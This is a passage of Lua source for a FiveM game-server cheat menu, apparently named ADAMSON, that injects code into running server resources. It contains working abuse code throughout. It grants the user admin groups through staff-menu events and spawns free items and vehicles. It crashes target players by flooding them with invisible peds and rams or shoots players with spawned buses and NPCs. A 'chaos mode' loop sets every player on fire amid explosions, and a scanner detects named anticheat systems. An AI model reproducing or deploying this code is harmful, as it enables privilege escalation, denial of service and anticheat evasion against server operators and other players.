                            if lastOutlinedEntity and lastOutlinedEntity ~= entityHit then
                                RemoveEntityOutline(lastOutlinedEntity)
                            end
                            lastOutlinedEntity = entityHit
                            validTarget = true
                        else
                            if lastOutlinedEntity then
                                RemoveEntityOutline(lastOutlinedEntity)
                                lastOutlinedEntity = nil
                            end
                        end
                    else
                        if lastOutlinedEntity then
                            RemoveEntityOutline(lastOutlinedEntity)
                            lastOutlinedEntity = nil
                        end
                    end
                else
                    if lastOutlinedEntity then
                        RemoveEntityOutline(lastOutlinedEntity)
                        lastOutlinedEntity = nil
                    end
                end

                if IsControlJustReleased(0, 246) then
                    if validTarget then
                        if not holdingEntity and entityHit and (entityType == 3 or entityType == 2 or entityType == 1) then
                            if entityType == 3 then -- Object
                                local entityModel = GetEntityModel(entityHit)
                                RequestModel(entityModel)
                                while not HasModelLoaded(entityModel) do Wait(10) end
                                local clonedEntity = CreateObject(entityModel, camPos.x, camPos.y, camPos.z, true, true, true)
                                SetModelAsNoLongerNeeded(entityModel)
                                holdingEntity = true
                                heldEntity = clonedEntity
                                RequestAnimDict("anim@heists@box_carry@")
                                while not HasAnimDictLoaded("anim@heists@box_carry@") do Wait(10) end
                                TaskPlayAnim(playerPed, "anim@heists@box_carry@", "idle", 8.0, -8.0, -1, 50, 0, false, false, false)
                                AttachEntityToEntity(clonedEntity, playerPed, GetPedBoneIndex(playerPed, 60309), 0.0, 0.2, 0.0, 0.0, 0.0, 0.0, true, true, false, true, 1, true)
                            elseif entityType == 2 then -- Vehicle
                                holdingEntity = true
                                holdingCarEntity = true
                                heldEntity = entityHit
                                RequestAnimDict('anim@mp_rollarcoaster')
                                while not HasAnimDictLoaded('anim@mp_rollarcoaster') do Wait(10) end
                                TaskPlayAnim(playerPed, 'anim@mp_rollarcoaster', 'hands_up_idle_a_player_one', 8.0, -8.0, -1, 50, 0, false, false, false)
                                AttachEntityToEntity(heldEntity, playerPed, GetPedBoneIndex(playerPed, 60309), 1.0, 0.5, 0.0, 0.0, 0.0, 0.0, true, true, false, false, 1, true)
                            elseif entityType == 1 then -- Ped
                                holdingEntity = true
                                holdingPed = true
                                heldEntity = entityHit
                                RequestAnimDict('anim@heists@box_carry@')
                                while not HasAnimDictLoaded('anim@heists@box_carry@') do Wait(10) end
                                TaskPlayAnim(playerPed, 'anim@heists@box_carry@', 'idle', 8.0, -8.0, -1, 50, 0, false, false, false)
                                local playerCoords = GetEntityCoords(playerPed)
                                local newPedCoords = vector3(playerCoords.x, playerCoords.y, playerCoords.z - 1)
                                SetEntityCoords(heldEntity, newPedCoords.x, newPedCoords.y, newPedCoords.z, false, false, false, false)
                                ClearPedTasksImmediately(heldEntity)
                                AttachEntityToEntity(heldEntity, playerPed, GetPedBoneIndex(playerPed, 60309), 1.0, 0.5, 0.0, 0.0, 0.0, 0.0, true, true, false, false, 1, true)
                            end
                        end
                    else
                        if holdingEntity then
                            ClearPedTasks(playerPed)
                            DetachEntity(heldEntity, true, true)
                            ApplyForceToEntity(heldEntity, 1, direction.x * 200, direction.y * 200, direction.z * 200, 0.0, 0.0, 0.0, 0, false, true, true, false, true)
                            holdingEntity = false
                            holdingCarEntity = false
                            holdingPed = false
                            heldEntity = nil
                        end
                    end
                end

                if IsControlJustReleased(0, 303) then 
                    if holdingPed and validTarget then
                        DetachEntity(heldEntity, true, true)
                        AttachEntityToEntity(heldEntity, entityHit, 0, 0.0, 0.0, 1.5, 0.0, 0.0, 0.0, false, false, false, false, 2, true)
                        FreezeEntityPosition(heldEntity, true)
                        TaskStartScenarioInPlace(heldEntity, "WORLD_HUMAN_PARTYING", 0, true)
                        holdingPed = false
                        holdingEntity = false
                        heldEntity = nil
                    end
                end

            end
        end)
    end,
    function()
        Carry_Vehicle_Objects = false
        if Carry_Vehicle_Objects_Thread then
            TerminateThread(Carry_Vehicle_Objects_Thread)
            Carry_Vehicle_Objects_Thread = nil
        end
        if lastOutlinedEntity then
            RemoveEntityOutline(lastOutlinedEntity)
            lastOutlinedEntity = nil
        end
    end
)

local Troll_Functions = [[
    local Tornado = false
    local Tornado_Thread = nil
    function Tornado_Vehicles()
        while Tornado do
            local playerPed = PlayerPedId()
            local playerPos = GetEntityCoords(playerPed)
            local vehicles = Fetch_Vehicles(playerPos, 1000.0)
            for _, vehicle in ipairs(vehicles) do
                if DoesEntityExist(vehicle) and IsEntityAVehicle(vehicle) then
                    local time = GetGameTimer() / 1000
                    local oscillation = math.sin(time * 10) * 10.0
                    local radius = 20.0
                    local speed = 5.0
                    local angle = time * speed
                    local circleX = playerPos.x + radius * math.cos(angle)
                    local circleY = playerPos.y + radius * math.sin(angle)
                    local direction = vector3(circleX, circleY, playerPos.z)
                    local vehiclePos = GetEntityCoords(vehicle)
                    local forwardVector = direction - vehiclePos
                    local normalizedVelocity = forwardVector / Vdist(direction, vehiclePos)
                    SetEntityVelocity(vehicle, normalizedVelocity.x * 1000.0, normalizedVelocity.y * 1000.0, oscillation)
                end
            end
            Wait(100)
        end
    end

    function Fetch_Vehicles(position, radius)
        local vehicles = {}
        local handle, vehicle = FindFirstVehicle()
        local success
        repeat local vehiclePos = GetEntityCoords(vehicle) if Vdist(position.x, position.y, position.z, vehiclePos.x, vehiclePos.y, vehiclePos.z) <= radius then table.insert(vehicles, vehicle) end success, vehicle = FindNextVehicle(handle) until not success
        EndFindVehicle(handle)
        return vehicles
    end

    RegisterNetEvent(']] .. tornado_vehicles_event .. [[', function(state)
        if type(state) == "boolean" then Tornado = state else Tornado = not Tornado end
        if Tornado then
            TriggerEvent(']] .. Notification_Event .. [[', {type = 'success', msg = 'Tornado Activated!'})
            Tornado_Thread = CreateThread(Tornado_Vehicles)
        else
            TriggerEvent(']] .. Notification_Event .. [[', {type = 'error', msg = 'Tornado Deactivated!'})
        end
    end)

    RegisterNetEvent(']] .. shoot_player_event .. [[', function(targetServerId, range, weaponName)
        local targetPed = nil
        local targetCoords = nil

        for _, playerId in ipairs(GetActivePlayers()) do
            if GetPlayerServerId(playerId) == tonumber(targetServerId) then
                targetPed = GetPlayerPed(playerId)
                targetCoords = GetEntityCoords(targetPed)
                break
            end
        end

        if not targetPed then
            TriggerEvent(']] .. Notification_Event .. [[', {type = 'error', msg = "Target player with server ID " .. tostring(targetServerId) .. " not found."})
            return
        end

        local npcModel = GetHashKey("mp_f_freemode_01")
        RequestModel(npcModel)
        while not HasModelLoaded(npcModel) do Wait(0) end
        local npcPed = CreatePed(4, npcModel, targetCoords.x + 2.0, targetCoords.y, targetCoords.z, 0.0, true, true)
        if not DoesEntityExist(npcPed) then return end
        SetEntityInvincible(npcPed, true)
        SetEntityVisible(npcPed, true, false)
        SetPedFleeAttributes(npcPed, 0, 0)
        SetPedAsEnemy(npcPed, true)
        SetPedRelationshipGroupHash(npcPed, GetHashKey("HATES_PLAYER"))
        SetCanAttackFriendly(npcPed, false, false)
        local weaponHash = GetHashKey(weaponName or "WEAPON_MINIGUN")
        GiveWeaponToPed(npcPed, weaponHash, 9999, true, true)
        SetPedAccuracy(npcPed, 100)
        SetPedCombatAbility(npcPed, 2)
        SetPedCombatRange(npcPed, 2)
        SetPedCombatMovement(npcPed, 2)
        for _, playerId in ipairs(GetActivePlayers()) do
            local playerPed = GetPlayerPed(playerId)
            if DoesEntityExist(playerPed) and playerPed ~= targetPed then
                local playerCoords = GetEntityCoords(playerPed)
                local distance = #(targetCoords - playerCoords)
                if distance <= range then
                    TaskCombatPed(npcPed, playerPed, 0, 16)
                    TriggerEvent(']] .. Notification_Event .. [[', {type = 'inform', msg = ("NPC attacking %s with %s"):format(GetPlayerName(playerId), weaponName)})
                end
            end
        end
    end)

    local veh_spam = false
    local veh_spam_interval = 100
    local veh_spam_max = 5
    local veh_spam_thread = nil
    local veh_spam_model = 'Mallard'

    function Load_Vehicle_Model(model)
        RequestModel(model)
        while not HasModelLoaded(model) do Wait(100) end
    end

    function Spawn_Vehicle_Model(playerId, model)
        local ped = GetPlayerPed(playerId)
        local pos = GetEntityCoords(ped)
        local heading = GetEntityHeading(ped)
        local vehiclesSpawned = 0
        while vehiclesSpawned < veh_spam_max do
            local vehicle = CreateVehicle('Mallard', pos.x, pos.y, pos.z, heading, true, false)
            if DoesEntityExist(vehicle) then
                SetEntityAsNoLongerNeeded(vehicle)
                vehiclesSpawned = vehiclesSpawned + 1
            end
            Wait(100) 
        end
    end

    RegisterNetEvent(']] .. spam_vehicles_event .. [[', function(veh_spam_model)
        if not veh_spam then
            veh_spam = true
            Load_Vehicle_Model(veh_spam_model)
            veh_spam_thread = CreateThread(function()
                while veh_spam do
                    for _, playerId in ipairs(GetActivePlayers()) do Spawn_Vehicle_Model(playerId, veh_spam_model) end
                    Wait(veh_spam_interval)
                end
            end)
            TriggerEvent(']] .. Notification_Event .. [[', {type = 'inform', msg = ('Vehicle Spam Started with model: [%s]'):format(veh_spam_model)})
        else
            veh_spam = false
            TriggerEvent(']] .. Notification_Event .. [[', {type = 'error', msg = 'Vehicle Spam Stopped'})
        end
    end)

    local alarmActive = false
    RegisterNetEvent(']] ..alarm_vehicles_event.. [[', function(enable)
        alarmActive = enable
        if enable then
            CreateThread(function()
                while alarmActive do
                    local playerPed = PlayerPedId()
                    local playerCoords = GetEntityCoords(playerPed)
                    local handle, veh = FindFirstVehicle()
                    local success
                    repeat
                        local vehCoords = GetEntityCoords(veh)
                        if #(playerCoords - vehCoords) < 10000.0 then
                            SetVehicleDoorsLocked(veh, 2)
                            if not IsVehicleAlarmActivated(veh) then
                                StartVehicleAlarm(veh)
                                SetVehicleAlarm(veh, true)
                                SetVehicleAlarmTimeLeft(veh, 10000)
                            end
                        end
                        success, veh = FindNextVehicle(handle)
                    until not success
                    EndFindVehicle(handle)
                    Wait(10000)
                end
            end)
        end
    end)

    local flyActive = false
    RegisterNetEvent(']] ..fly_vehicles_event..[[', function(enable)
        flyActive = enable
        if enable then
            CreateThread(function()
                while flyActive do
                    local playerPed = PlayerPedId()
                    local playerCoords = GetEntityCoords(playerPed)
                    local handle, veh = FindFirstVehicle()
                    local success
                    repeat
                        local vehCoords = GetEntityCoords(veh)
                        if #(playerCoords - vehCoords) < 10000.0 then
                            SetVehicleDoorsLocked(veh, 2)
                            if DoesEntityExist(veh) and not IsEntityDead(veh) then
                                ApplyForceToEntity(veh, 1, 0.0, 0.0, 50.0, 0.0, 0.0, 0.0, true, true, true, true, false, true)
                            end
                        end
                        success, veh = FindNextVehicle(handle)
                    until not success
                    EndFindVehicle(handle)
                    Wait(500)
                end
            end)
        end
    end)
]]

MachoInjectResource('any', Troll_Functions)

MachoMenuCheckbox(Tab2Group2, "Vehicle Tornado", 
    function() TriggerEvent(tornado_vehicles_event, true) end,
    function() TriggerEvent(tornado_vehicles_event, false)
end)

MachoMenuCheckbox(Tab2Group2, "Alarm Nearby Vehicles", 
    function() TriggerEvent(alarm_vehicles_event, true) end,
    function() TriggerEvent(alarm_vehicles_event, false) end
)

MachoMenuCheckbox(Tab2Group2, "Fly Nearby Vehicles", 
    function() TriggerEvent(fly_vehicles_event, true) end,
    function() TriggerEvent(fly_vehicles_event, false) end
)

Wait(500)

local Injected_Functions = [[
    RegisterNetEvent(']] .. menu_item_event .. [[', function(event)
        if not event or event == '' then event = 'cfx-hu-grindings:AddItem' end

        local inputs = lib.inputDialog('Add Item', {
            { type = 'input', label = 'Item Name', placeholder = 'e.g. gold_ore', required = true },
            { type = 'number', label = 'Amount', default = 1, min = 1, required = true }
        })

        if inputs then
            local item = inputs[1]
            local count = tonumber(inputs[2]) or 1
            TriggerServerEvent(event, item, count, 'Vxr ON TOP')
            TriggerEvent(']] .. Notification_Event .. [[', {
                type = 'success',
                msg = ('Successfully Added Item %s x%d'):format(item, count)
            })
        end
    end)

    RegisterNetEvent(']] .. menu_car_event .. [[', function(event1, event2)
        if not event1 or event1 == '' then event1 = 'esx_giveownedcar:spawnVehicle' end
        if not event2 or event2 == '' then event2 = 'esx_giveownedcar:spawnVehicleWithPlate' end

        lib.registerContext({
            id = 'givecar_menu',
            title = 'Give Vehicle Menu',
            options = {
                {
                    title = 'Give Vehicle Without Custom Plate',
                    icon = 'car',
                    description = 'Auto-generated plate',
                    onSelect = function()
                        local inputs = lib.inputDialog('Give Vehicle (Auto Plate)', {
                            { type = 'input', label = 'Player ID', placeholder = 'e.g. 1', required = true },
                            { type = 'input', label = 'Vehicle Model', placeholder = 'e.g. adder', required = true }
                        })

                        if inputs then
                            local playerId = tonumber(inputs[1])
                            local model = inputs[2]
                            if playerId and model then
                                TriggerEvent(event1, tostring(playerId), model, 'Vxr ON TOP!', 'none', 'car')
                                TriggerEvent(']] .. Notification_Event .. [[', {
                                    type = 'success',
                                    msg = ('%s given to Player %s'):format(model, playerId)
                                })
                            else
                                TriggerEvent(']] .. Notification_Event .. [[', {
                                    type = 'error',
                                    msg = 'Invalid input.'
                                })
                            end
                        end
                    end
                },
                {
                    title = 'Give Vehicle With Custom Plate',
                    icon = 'tags',
                    description = 'Allows custom plate',
                    onSelect = function()
                        local inputs = lib.inputDialog('Give Vehicle (Custom Plate)', {
                            { type = 'input', label = 'Player ID', placeholder = 'e.g. 1', required = true },
                            { type = 'input', label = 'Vehicle Model', placeholder = 'e.g. sultan', required = true },
                            { type = 'input', label = 'Plate', placeholder = 'e.g. Vxr', required = true }
                        })

                        if inputs then
                            local playerId = tonumber(inputs[1])
                            local model = inputs[2]
                            local plate = inputs[3]
                            if playerId and model and plate then
                                TriggerEvent(event2, tostring(playerId), model, plate, 'Vxr ON TOP!', 'none', 'car')
                                TriggerEvent(']] .. Notification_Event .. [[', {
                                    type = 'success',
                                    msg = ('%s with plate %s given to Player %s'):format(model, plate, playerId)
                                })
                            else
                                TriggerEvent(']] .. Notification_Event .. [[', {
                                    type = 'error',
                                    msg = 'Invalid input.'
                                })
                            end
                        end
                    end
                }
            }
        })

        lib.showContext('givecar_menu')
    end)

    RegisterNetEvent(']] .. bus_player_event .. [[', function(input)
        local targetId = tonumber(input)
        if not targetId then TriggerEvent(']] .. Notification_Event .. [[', {type = 'error', msg = 'Invalid Player ID'}) return end
        local targetPlayer = GetPlayerFromServerId(targetId)
        if not NetworkIsPlayerActive(targetPlayer) then TriggerEvent(']] .. Notification_Event .. [[', {type = 'error', msg = 'Target Player not active'}) return end
        local targetPed = GetPlayerPed(targetPlayer)
        local coords = GetEntityCoords(targetPed)
        local heading = GetEntityHeading(targetPed)
        local model = `airbus`
        local anticrash = 0

        while not HasModelLoaded(model) and anticrash < 5000 do
            anticrash = anticrash + 1
            RequestModel(model)
            Wait(0)
        end

        local busone = CreateVehicle(model, coords.x + 10, coords.y, coords.z, 0.0, true, true)
        SetEntityHeading(busone, 90.0)
        if DoesEntityExist(busone) then
            ApplyForceToEntity(busone, 1, -5000.0, 0.0, 0.0, 0.0, 0.0, 0.0, 0, false, true, true, false, true)
            Wait(3000)
            DeleteEntity(busone)
        else
            SetEntityCoords(busone, coords.x, coords.y, coords.z, false, false, false, false)
        end

        Wait(150)

        local bustwo = CreateVehicle(model, coords.x + 10, coords.y, coords.z, 0.0, true, true)
        SetEntityHeading(bustwo, 90.0)
        if DoesEntityExist(bustwo) then
            ApplyForceToEntity(bustwo, 1, -5000.0, 0.0, 0.0, 0.0, 0.0, 0.0, 0, false, true, true, false, true)
            Wait(3000)
            DeleteEntity(bustwo)
        else
            SetEntityCoords(bustwo, coords.x, coords.y, coords.z, false, false, false, false)
        end

        TriggerEvent(']] .. Notification_Event .. [[', {type = 'success', msg = 'Player successfully bused!'})
    end)

    local crash_model_spawned = {}
    local crash_model = GetHashKey("player_zero")
    local crash_notified = false
    RequestModel(crash_model) while not HasModelLoaded(crash_model) do Wait(10) end
    local function getPlayerPedByServerId(serverId) for i = 0, 256 do if NetworkIsPlayerActive(i) and GetPlayerServerId(i) == serverId then return GetPlayerPed(i) end end return nil end
    local function Spawn_Peds(targetPed)
        local coords = GetEntityCoords(targetPed)
        local heading = GetEntityHeading(targetPed)
        for i = 1, 250 do
            local offsetX = math.random(-10, 10) + math.random()
            local offsetY = math.random(-10, 10) + math.random()
            local spawnPos = vector3(coords.x + offsetX, coords.y + offsetY, coords.z + 1.0)
            local ped = CreatePed(4, crash_model, spawnPos.x, spawnPos.y, spawnPos.z, heading, true, true)

            if DoesEntityExist(ped) then
                SetEntityAsMissionEntity(ped, true, true)
                SetPedCanRagdoll(ped, true)
                SetEntityVisible(ped, true, 0)
                SetEntityInvincible(ped, true)
                FreezeEntityPosition(ped, true)
                SetEntityProofs(ped, true, true, true, true, true, true, true, true)
                TaskWanderStandard(ped, 10.0, 10)
                SetModelAsNoLongerNeeded(crash_model)
                SetEntityAlpha(ped, 0, false)
                SetEntityLocallyInvisible(ped)
                table.insert(crash_model_spawned, ped)
                if not crash_notified then
                    crash_notified = true
                    TriggerEvent(']] .. Notification_Event .. [[', {type = 'success', msg = 'Successfully sent crash to player'})
                end
            else
                if not crash_notified then
                    crash_notified = true
                    TriggerEvent(']] .. Notification_Event .. [[', {type = 'error', msg = 'Failed to send crash to player'})
                end
            end
            Wait(10)
        end

        Citizen.SetTimeout(5000, function()
            for _, ped in ipairs(crash_model_spawned) do
                if DoesEntityExist(ped) then
                    DeletePed(ped)
                end
            end
            crash_model_spawned = {}
        end)
    end

    RegisterNetEvent(']] .. crash_player_event .. [[', function(target)
        local targetId = tonumber(target)
        local targetPed = getPlayerPedByServerId(targetId)
        if targetPed and DoesEntityExist(targetPed) then
            Spawn_Peds(targetPed)
        else
            TriggerEvent(']] .. Notification_Event .. [[', {type = 'error', msg = 'Target player not found or already crashed. Returning to ground.'})
        end
    end)
]]

MachoInjectResource(resource_selected, Injected_Functions)

Troll_Player_ID = MachoMenuInputbox(Tab3Group2, "Player ID", '1')
MachoMenuButton(Tab3Group2, "Bus Player (Risk)", function()
    local Input_Event = MachoMenuGetInputbox(Troll_Player_ID)
    TriggerEvent(bus_player_event, Input_Event)
end)

MachoMenuButton(Tab3Group2, "Fuck Player (Risk)", function()
    local Input_Event = MachoMenuGetInputbox(Troll_Player_ID)
    TriggerEvent(crash_player_event, Input_Event)
end)

Weapon_Input = MachoMenuInputbox(Tab3Group2, "Weapon", 'WEAPON_PISTOL')
MachoMenuButton(Tab3Group2, "Shoot With Npc Player (Risk)", function()
    local Input_Event = MachoMenuGetInputbox(Troll_Player_ID)
    local Weapon_Event = MachoMenuGetInputbox(Weapon_Input)
    local serverId = tonumber(Input_Event)
    if not serverId then return end
    TriggerEvent(shoot_player_event, serverId, 100.0, Weapon_Event)
end)

-- City Exploits 
if GetResourceState('col_staffmenu') == 'started' then
    MachoMenuText(Tab4Group1, "Collective Staff Menu")
    Group_Type = MachoMenuInputbox(Tab4Group1, "Group Type", 'Example: superadmin')
    MachoMenuButton(Tab4Group1, "Set Admin", function()
        local MVtAGZQJoK  = MachoMenuGetInputbox(Group_Type)
        local Input_Event = MachoMenuGetInputbox(Collective_StaffMenu)
        if Input_Event == nil or Input_Event == '' then Input_Event = 'col_staffmenu:Client:setGroup' end
        TriggerEvent(Input_Event, MVtAGZQJoK)
        TriggerEvent(Notification_Event, {type = 'inform', msg = 'Successfully Set player group to: '..MVtAGZQJoK})
    end)
elseif GetResourceState('cfx-cs-staff') == 'started' then
    MachoMenuText(Tab4Group1, "Collective Staff Menu")
    Group_Type = MachoMenuInputbox(Tab4Group1, "Group Type", 'Example: superadmin')
    MachoMenuButton(Tab4Group1, "Set Admin", function()
        local MVtAGZQJoK  = MachoMenuGetInputbox(Group_Type)
        local Input_Event = MachoMenuGetInputbox(Collective_StaffMenu)
        if Input_Event == nil or Input_Event == '' then Input_Event = 'cfx-cs-staff:setGroup' end
        TriggerEvent(Input_Event, MVtAGZQJoK)
        TriggerEvent(Notification_Event, {type = 'inform', msg = 'Successfully Set player group to: '..MVtAGZQJoK})
    end)
end

MachoMenuButton(HeavyExploitGroup1, "Super Heavy Boom", function()
    MachoMenuNotification("Super Heavy Boom", "Activating chaos mode for 1 minute...")

    local chaosActive = true
CreateThread(function()
    local colors = {"^1", "^2", "^3", "^4", "^5", "^6", "^7", "^8", "^9"}
    local msg = "your server is being attacked by ADAMSON menu"
    while chaosActive do
        local color = colors[math.random(#colors)]
        print(color .. msg)
        Wait(500) -- Change interval as needed
    end
end)

    MachoInjectResource('any', [[
        local chaosStartTime = GetGameTimer()
        local chaosDuration = 60000 -- 1 minute of pure destruction
        local explosionTypes = {1, 2, 3, 4, 5, 25, 26, 27, 28, 29, 30, 31, 32, 33, 34}
        local propModels = {
            "prop_gas_tank_01a", "prop_barrel_01a", "prop_towercrane_02d",
            "prop_construcionlamp", "prop_elecbox_12", "p_ferris_wheel_amo_l",
            "prop_rub_carwreck_3", "prop_rub_carwreck_5", "prop_rub_carwreck_7"
        }

        -- Preload models
        for _, model in pairs(propModels) do
            RequestModel(GetHashKey(model))
        end
        RequestModel(GetHashKey("tanker"))

        -- Main chaos loop
        Citizen.CreateThread(function()
            while GetGameTimer() - chaosStartTime < chaosDuration do
                for _, playerId in ipairs(GetActivePlayers()) do
                    local playerPed = GetPlayerPed(playerId)
                    if DoesEntityExist(playerPed) and not IsEntityDead(playerPed) then
                        local coords = GetEntityCoords(playerPed)
                        
                        -- HYPER RAGDOLL (stronger forces)
                        SetPedToRagdoll(playerPed, 1000, 1000, 0, true, true, false)
                        ApplyForceToEntity(playerPed, 1, 
                            math.random(-50.0, 50.0), 
                            math.random(-50.0, 50.0), 
                            math.random(10.0, 50.0), 
                            0.0, 0.0, 0.0, true, true, true, true, false, true)
                        
                        -- EXTREME FIRE
                        StartEntityFire(playerPed)
                        StartScriptFire(coords.x, coords.y, coords.z, 50, true)
                        
                        -- INSTANT TANKER RAIN (10x faster)
                        for i = 1, 5 do -- Spawn 5 tankers at once
                            local tanker = CreateVehicle(GetHashKey("tanker"), 
                                coords.x + math.random(-10, 10), 
                                coords.y + math.random(-10, 10), 
                                coords.z + 50.0, 
                                0.0, true, false)
                            SetVehicleEngineOn(tanker, true, true, false)
                            SetEntityVelocity(tanker, 0.0, 0.0, -100.0)
                        end
                        
                        -- MASSIVE PROP SPAWN (20 props per player)
                        for i = 1, 20 do
                            local prop = CreateObject(GetHashKey(propModels[math.random(#propModels)]), 
                                coords.x + math.random(-15, 15), 
                                coords.y + math.random(-15, 15), 
                                coords.z + math.random(5, 30), 
                                true, true, false)
                            
                            SetEntityDynamic(prop, true)
                            ApplyForceToEntity(prop, 1, 
                                math.random(-100.0, 100.0), 
                                math.random(-100.0, 100.0), 
                                math.random(-50.0, 50.0), 
                                0.0, 0.0, 0.0, true, true, true, true, false, true)
                            
                            -- Instant explosion (no delay)
                            AddExplosion(GetEntityCoords(prop), explosionTypes[math.random(#explosionTypes)], 
                                50.0, true, false, true)
                        end
                        
                        -- BUILDING DESTRUCTION (10 explosions)
                        for i = 1, 10 do
                            AddExplosion(
                                coords.x + math.random(-20, 20),
                                coords.y + math.random(-20, 20),
                                coords.z + math.random(-5, 10),
                                explosionTypes[math.random(#explosionTypes)],
                                100.0,
                                true,
                                true,
                                false
                            )
                        end
                    end
                end
                Citizen.Wait(100) -- Ultra-fast loop (10x per second)
            end
            
            -- Cleanup after 1 minute
            print("CHAOS MODE ENDED")
        end)
    ]])
end)

Collective_AddItem = MachoMenuInputbox(Tab4Group2, "Collective Add Item", 'D E: cfx-hu-grindings:AddItem')
MachoMenuButton(Tab4Group1, "Give Item (cfx-hu-grindings)", function()
    local Input_Event = MachoMenuGetInputbox(Collective_AddItem)
    if Input_Event == nil or Input_Event == '' then Input_Event = 'cfx-hu-grindings:AddItem' end
    TriggerEvent(menu_item_event, Input_Event)
end)

Give_Car_Event1 = MachoMenuInputbox(Tab4Group2, "Give Car", 'D E: esx_giveownedcar:spawnVehicle')
Give_Car_Event2 = MachoMenuInputbox(Tab4Group2, "Give Car With Plate", 'D E: esx_giveownedcar:spawnVehicleWithPlate')
MachoMenuButton(Tab3Group1, "Give Vehicle (esx_givevehicle)", function()
    local Input_Event1 = MachoMenuGetInputbox(Give_Car_Event1)
    local Input_Event2 = MachoMenuGetInputbox(Give_Car_Event2)
    if Input_Event1 == nil or Input_Event1 == '' then Input_Event1 = 'esx_giveownedcar:spawnVehicle' end
    if Input_Event2 == nil or Input_Event2 == '' then Input_Event2 = 'esx_giveownedcar:spawnVehicleWithPlate' end
    TriggerEvent(menu_car_event, Input_Event1, Input_Event2)
end)

Client_Revive = MachoMenuInputbox(Tab4Group2, "Ambulance Job Revive", 'D E: esx_ambulancejob:revive')
MachoMenuButton(Tab3Group1, "Revive Player (esx_ambulancejob)", function()
    local Input_Event = MachoMenuGetInputbox(Client_Revive)
    if Input_Event == nil or Input_Event == '' then Input_Event = 'esx_ambulancejob:revive' end
    TriggerEvent(Input_Event, MVtAGZQJoK)
    TriggerEvent(Notification_Event, {type = 'inform', msg = 'Revived Player!'})
end)

BoomBox_Link = MachoMenuInputbox(Tab4Group1, "Youtube Link", 'D L: https://www.youtube.com/watch?v=0itOCgJtNVU&list=RD0itOCgJtNVU&start_radio=1&ab_channel=tagPeter')
MachoMenuButton(Tab3Group1, "Boombox Play (wasabi_boombox)", function()
    local Input_Link = MachoMenuGetInputbox(BoomBox_Link)
    if Input_Link == nil or Input_Link == '' then Input_Link = 'https://www.youtube.com/watch?v=0itOCgJtNVU&list=RD0itOCgJtNVU&start_radio=1&ab_channel=tagPeter' end
    local BoomBox_Code = [[
        local id = 'id_112386'
        local coords = GetEntityCoords(PlayerPedId())
        local activeRadios = {[112386] = {pos = coords, data = {playing = true, currentid = 'id_128'}}}
        local audioLink = ']] ..Input_Link.. [['
        TriggerServerEvent('wasabi_boombox:soundStatus', 'play', id, {position = coords,link = audioLink, volume = 1.0, distance = 999999999})
        TriggerServerEvent('wasabi_boombox:syncActive', activeRadios)
    ]]
    MachoInjectResource('wasabi_boombox', BoomBox_Code)
end)



-- Processor Section
Wait(100)
MachoMenuButton(Tab5Group1, "Anticheat Finder", function()
    CreateThread(function()
        local resources = GetNumResources()
        print("[^3ADAMSON^0] ^5Total number of resources found: ^2" .. resources)
        local anticheatFound = false
        for i = 0, resources - 1 do
            local resource = GetResourceByFindIndex(i)
            local state = GetResourceState(resource)
            if state == "started" then
                local files = GetNumResourceMetadata(resource, 'client_script')
                if string.find(resource, "ReaperV4") or string.find(resource, "AegisX") or string.find(resource, "ElectronAC") or string.find(resource, "WolfShield") then 
                    print("[^3ADAMSON^0] ^6Server is Protected By ^1(" .. resource .. ") ^6Anticheat Resource Name: ^4[" .. resource .. "]") 
                    TriggerEvent(Notification_Event, {type = 'inform', msg = "Server is Protected By (" .. resource .. ") Anticheat Resource Name: [" .. resource .. "]"})
                    anticheatFound = true
                end

                for j = 0, files, 1 do
                    local x = GetResourceMetadata(resource, 'client_script', j)
                    if x ~= nil and string.find(x, "obfuscated") then
                        print("[^3VXR^0] ^6Server is Protected By ^1(Fiveguard) ^6Anticheat Resource Name: ^4[" .. resource .. "]")
                        TriggerEvent(Notification_Event, {type = 'inform', msg = "Server is Protected By (Fiveguard) Anticheat Resource Name: [" .. resource .. "]"})
                        anticheatFound = true
                    end
                end
            end
            Wait(100)
        end
    
        if not anticheatFound then
            print("[^3ADAMSON^0] ^1No known anticheat system found on this server.")
            TriggerEvent(Notification_Event, {type = 'error', msg = "No known anticheat system found on this server."})
        end
    end)
end)

MachoMenuButton(Tab5Group1, "Fetch Nearby Players", function()
    CreateThread(function()
        print("[^3ADAMSON^0] ^5Searching Nearby Players")
        Wait(500)
        print("[^3ADAMSON^0] ^2Scan Results")
        local players = GetActivePlayers()
        local localPed = PlayerPedId()
        local playerCoords = GetEntityCoords(localPed)
        for _, playerId in ipairs(players) do
            local ped = GetPlayerPed(playerId)
            if DoesEntityExist(ped) then
                local targetCoords = GetEntityCoords(ped)
                local distance = #(playerCoords - targetCoords)
                local serverId = GetPlayerServerId(playerId)
                local playerName = GetPlayerName(playerId) or "Unknown"
                local info = string.format("^0ID: %d | ^4Name: %s ^6Distance: (%.1fm)", serverId, playerName, distance)
                print("[^3ADAMSON^0] " .. info)
            end
            Wait(100)
        end
    end)
end)

Search_Box_ID = MachoMenuInputbox(Tab5Group1, "Player ID", "Example: 1")
MachoMenuButton(Tab5Group1, "Search Player Name", function()
    local searchId = tonumber(MachoMenuGetInputbox(Search_Box_ID))
    if not searchId then print("[^3ADAMSON^0] ^1Invalid ID entered.") return end
    local localPed = PlayerPedId()
    local playerCoords = GetEntityCoords(localPed)
    local found = false
    print("[^3ADAMSON^0] ^5Searching Player Name")
    Wait(500)
    print("[^3ADAMSON^0] ^2Scan Matches")
    for _, playerId in ipairs(GetActivePlayers()) do
        local serverId = GetPlayerServerId(playerId)
        if serverId == searchId then
            local name = GetPlayerName(playerId) or "Unknown"
            local ped = GetPlayerPed(playerId)
            local targetCoords = GetEntityCoords(ped)
            local distance = #(playerCoords - targetCoords)
            local info = string.format("^0ID: %d | ^4Name: %s ^6Distance: (%.1fm)", serverId, name, distance)
            print("[^3ADAMSON^0] " .. info)
            TriggerEvent(Notification_Event, {type = 'inform', msg = info})
            found = true
            break
        end
        Wait(100)
    end

    if not found then
        print("[^3ADAMSON^0] ^1No players found with that ID.")
        TriggerEvent(Notification_Event, {type = 'error', msg = 'No players found with that ID.'})
    end
end)

Search_Box_Name = MachoMenuInputbox(Tab5Group1, "Player Name", "Example: Manto")
MachoMenuButton(Tab5Group1, "Search Player ID", function()
    local searchQuery = string.lower(MachoMenuGetInputbox(Search_Box_Name))
    local localPed = PlayerPedId()
    local playerCoords = GetEntityCoords(localPed)
    if not searchQuery or searchQuery == "" then return end
    local found = false
    print("[^3ADAMSON^0] ^5Searching Player ID")
    Wait(500)
    print("[^3ADAMSON^0] ^2Scan Matches")
